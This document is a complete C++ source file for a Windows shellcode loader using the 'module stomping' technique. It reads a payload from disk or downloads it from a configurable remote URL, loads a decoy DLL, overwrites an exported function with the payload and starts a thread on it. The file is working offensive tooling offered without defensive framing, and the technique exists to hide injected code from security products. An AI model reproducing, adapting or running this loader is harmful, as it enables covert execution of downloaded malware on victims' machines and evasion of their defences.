// 2.0 Module Stomping loader
// LoadLibrary(decoy DLL) -> GetProcAddress(target func) ->
// VirtualProtect(func, RW) -> memcpy(payload) -> VirtualProtect(func, old) ->
// CreateThread(start = func)
#include <windows.h>
#include <wininet.h>

#include <algorithm>
#include <cctype>
#include <cstring>
#include <fstream>
#include <iostream>
#include <string>
#include <vector>

#pragma comment(lib, "wininet.lib")

struct Config {
    std::string type;
    std::string path;
    std::string dll;
    std::string function;
};

static std::string Trim(const std::string& s) {
    size_t start = 0;
    while (start < s.size() && std::isspace(static_cast<unsigned char>(s[start]))) start++;
    size_t end = s.size();
    while (end > start && std::isspace(static_cast<unsigned char>(s[end - 1]))) end--;
    return s.substr(start, end - start);
}

static std::string ToLower(std::string s) {
    std::transform(s.begin(), s.end(), s.begin(), [](unsigned char c) { return static_cast<char>(std::tolower(c)); });
    return s;
}

static std::string GetModuleDir() {
    char path[MAX_PATH] = {};
    DWORD len = GetModuleFileNameA(NULL, path, MAX_PATH);
    std::string full(path, len);
    size_t pos = full.find_last_of("\\/");
    return (pos == std::string::npos) ? "." : full.substr(0, pos);
}

static std::string DirName(const std::string& path) {
    size_t pos = path.find_last_of("\\/");
    return (pos == std::string::npos) ? "." : path.substr(0, pos);
}

static bool IsAbsolutePath(const std::string& p) {
    if (p.size() >= 2 && p[1] == ':') return true;
    return !p.empty() && (p[0] == '\\' || p[0] == '/');
}

static std::string JoinPath(const std::string& dir, const std::string& file) {
    if (dir.empty() || dir == ".") return file;
    if (dir.back() == '\\' || dir.back() == '/') return dir + file;
    return dir + "\\" + file;
}

static bool FileExists(const std::string& path) {
    DWORD attrs = GetFileAttributesA(path.c_str());
    return attrs != INVALID_FILE_ATTRIBUTES && !(attrs & FILE_ATTRIBUTE_DIRECTORY);
}

static bool LoadConfig(const std::string& file, Config& cfg) {
    std::ifstream in(file);
    if (!in) return false;
    std::string line;
    while (std::getline(in, line)) {
        line = Trim(line);
        if (line.empty() || line[0] == '#' || line[0] == ';') continue;
        size_t eq = line.find('=');
        if (eq == std::string::npos) continue;
        std::string key = ToLower(Trim(line.substr(0, eq)));
        std::string value = Trim(line.substr(eq + 1));
        if (key == "type") cfg.type = ToLower(value);
        else if (key == "path") cfg.path = value;
        else if (key == "dll") cfg.dll = value;
        else if (key == "function") cfg.function = value;
    }
    return !cfg.type.empty() && !cfg.path.empty() && !cfg.dll.empty() && !cfg.function.empty();
}

static bool ReadLocalFile(const std::string& path, std::vector<BYTE>& out) {
    std::ifstream in(path, std::ios::binary);
    if (!in) return false;
    in.seekg(0, std::ios::end);
    std::streamoff size = in.tellg();
    if (size <= 0) return false;
    in.seekg(0, std::ios::beg);
    out.resize(static_cast<size_t>(size));
    in.read(reinterpret_cast<char*>(out.data()), size);
    return true;
}

static bool DownloadRemote(const std::string& url, std::vector<BYTE>& out) {
    HINTERNET hInternet = InternetOpenA("Mozilla/5.0", INTERNET_OPEN_TYPE_PRECONFIG, NULL, NULL, 0);
    if (!hInternet) return false;
    HINTERNET hUrl = InternetOpenUrlA(hInternet, url.c_str(), NULL, 0, INTERNET_FLAG_RELOAD, 0);
    if (!hUrl) {
        InternetCloseHandle(hInternet);
        return false;
    }
    BYTE buf[4096];
    DWORD read = 0;
    while (InternetReadFile(hUrl, buf, sizeof(buf), &read) && read > 0) {
        out.insert(out.end(), buf, buf + read);
    }
    InternetCloseHandle(hUrl);
    InternetCloseHandle(hInternet);
    return !out.empty();
}

static std::string ResolveDllPath(const std::string& dll, const std::string& configDir) {
    if (IsAbsolutePath(dll)) return dll;
    std::string candidate = JoinPath(configDir, dll);
    if (FileExists(candidate)) return candidate;
    return dll;
}

int main(int argc, char** argv) {
    std::string exeDir = GetModuleDir();
    std::string configPath;

    if (argc > 1) {
        configPath = argv[1];
    } else if (FileExists(JoinPath(exeDir, "config.conf"))) {
        configPath = JoinPath(exeDir, "config.conf");
    } else if (FileExists(JoinPath(exeDir, "..\\config.conf"))) {
        configPath = JoinPath(exeDir, "..\\config.conf");
    } else {
        std::cerr << "[-] config.conf not found" << std::endl;
        return 1;
    }

    Config cfg;
    if (!LoadConfig(configPath, cfg)) {
        std::cerr << "[-] Failed to parse config (need type, path, dll, function): " << configPath << std::endl;
        return 1;
    }

    std::vector<BYTE> payload;
    std::string configDir = DirName(configPath);

    if (cfg.type == "local-file") {
        std::string filePath = IsAbsolutePath(cfg.path) ? cfg.path : JoinPath(configDir, cfg.path);
        if (!ReadLocalFile(filePath, payload)) {
            std::cerr << "[-] Failed to read local file: " << filePath << std::endl;
            return 1;
        }
        std::cout << "[+] Loaded " << payload.size() << " bytes from " << filePath << std::endl;
    } else if (cfg.type == "remote-url") {
        if (!DownloadRemote(cfg.path, payload)) {
            std::cerr << "[-] Failed to download: " << cfg.path << std::endl;
            return 1;
        }
        std::cout << "[+] Downloaded " << payload.size() << " bytes from " << cfg.path << std::endl;
    } else {
        std::cerr << "[-] Unknown type in config: " << cfg.type << std::endl;
        return 1;
    }

    std::string dllPath = ResolveDllPath(cfg.dll, configDir);
    HMODULE hModule = LoadLibraryA(dllPath.c_str());
    if (!hModule) {
        std::cerr << "[-] LoadLibrary failed for " << dllPath << ": " << GetLastError() << std::endl;
        return 1;
    }
    std::cout << "[+] Loaded module " << dllPath << " at " << hModule << std::endl;

    PVOID pTargetFunc = reinterpret_cast<PVOID>(GetProcAddress(hModule, cfg.function.c_str()));
    if (!pTargetFunc) {
        std::cerr << "[-] GetProcAddress failed for " << cfg.function << ": " << GetLastError() << std::endl;
        return 1;
    }
    std::cout << "[+] Target function " << cfg.function << " at " << pTargetFunc << std::endl;

    DWORD oldProtect = 0;
    if (!VirtualProtect(pTargetFunc, payload.size(), PAGE_READWRITE, &oldProtect)) {
        std::cerr << "[-] VirtualProtect(RW) failed: " << GetLastError() << std::endl;
        return 1;
    }

    memcpy(pTargetFunc, payload.data(), payload.size());

    DWORD tmpProtect = 0;
    if (!VirtualProtect(pTargetFunc, payload.size(), oldProtect, &tmpProtect)) {
        std::cerr << "[-] VirtualProtect(restore) failed: " << GetLastError() << std::endl;
        return 1;
    }

    DWORD threadId = 0;
    HANDLE hThread = CreateThread(NULL, 0, reinterpret_cast<LPTHREAD_START_ROUTINE>(pTargetFunc), NULL, 0, &threadId);
    if (!hThread) {
        std::cerr << "[-] CreateThread failed: " << GetLastError() << std::endl;
        return 1;
    }

    std::cout << "[+] Thread running at stomped function " << pTargetFunc << std::endl;
    WaitForSingleObject(hThread, INFINITE);
    CloseHandle(hThread);
    return 0;
}
